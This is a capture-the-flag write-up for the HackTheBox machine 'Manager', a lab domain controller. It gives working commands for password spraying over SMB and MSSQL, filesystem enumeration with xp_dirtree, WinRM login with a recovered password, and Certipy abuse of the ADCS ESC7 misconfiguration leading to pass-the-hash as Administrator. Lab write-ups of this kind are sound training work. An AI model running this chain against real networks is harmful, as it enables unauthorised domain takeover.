---
title: "HTB: Manager — MSSQL + ADCS ESC7"
section: ctf
date: 2025-04-01
excerpt: "Writeup for HTB \"Manager\". Covers MSSQL filesystem enumeration via xp_dirtree, discovering web backup credentials, and exploiting ADCS ESC7 to escalate to Domain Admin."
tags:
  - "HackTheBox"
  - "Windows"
  - "Active Directory"
  - "ADCS"
  - "Medium"
difficulty: medium
draft: false
---

## Machine Info

**OS:** Windows Server 2019 (Domain Controller)  |  **Difficulty:** Medium  |  **IP:** 10.10.11.236

## Enumeration

```bash
nmap -sC -sV -p- 10.10.11.236

Notable open ports:
  53   DNS
  88   Kerberos  ← DC confirmed
  389  LDAP
  445  SMB
  1433 MSSQL
  5985 WinRM
  3268 Global Catalog LDAP
```

## User Enumeration

RID cycling over SMB (null session) to enumerate domain users:

```bash
crackmapexec smb 10.10.11.236 --rid-brute
```

Test all users against MSSQL with default/weak passwords using a username-as-password spray:

```bash
crackmapexec mssql 10.10.11.236 -u users.txt -p users.txt --no-bruteforce
```

Hit: `operator:operator`

## MSSQL Filesystem Enumeration

Connect and enumerate the web root via `xp_dirtree`:

```bash
impacket-mssqlclient 'operator:operator@10.10.11.236'
SQL> EXEC xp_dirtree 'C:\inetpub\wwwroot\', 1, 1
```

Find `.old-conf.zip` backup. Download via the HTTP service → contains credentials for user `raven`.

## WinRM → User

```bash
evil-winrm -i 10.10.11.236 -u raven -p 'R4v3nBe5tD3veloP3r!123'
```

## ADCS ESC7 Privilege Escalation

Enumerate certificates with Certipy:

```bash
certipy find -u raven@manager.htb -p 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.10.11.236 -vulnerable
```

`raven` has **Manage CA** right on the CA — ESC7 condition. Steps:

1. Grant yourself *Manage Certificates* right
2. Enable the vulnerable `SubCA` template
3. Request a certificate for `Administrator` (will fail, but saves the private key)
4. Issue the pending certificate as CA manager
5. Retrieve the issued cert
6. Use `certipy auth` to get a TGT / NTLM hash for Administrator

```bash
certipy auth -pfx administrator.pfx -dc-ip 10.10.11.236
```

Pass-the-Hash or PTT → root shell.

## Key Takeaways

- Username-as-password spray is always worth running against MSSQL
- xp\_dirtree doesn't need sysadmin — it just needs the filesystem ACL
- ADCS misconfigurations are extremely common in real-world AD environments; run Certipy on every engagement
- ESC7 requires CA Manager rights — always enumerate CA ACLs, not just template ACLs
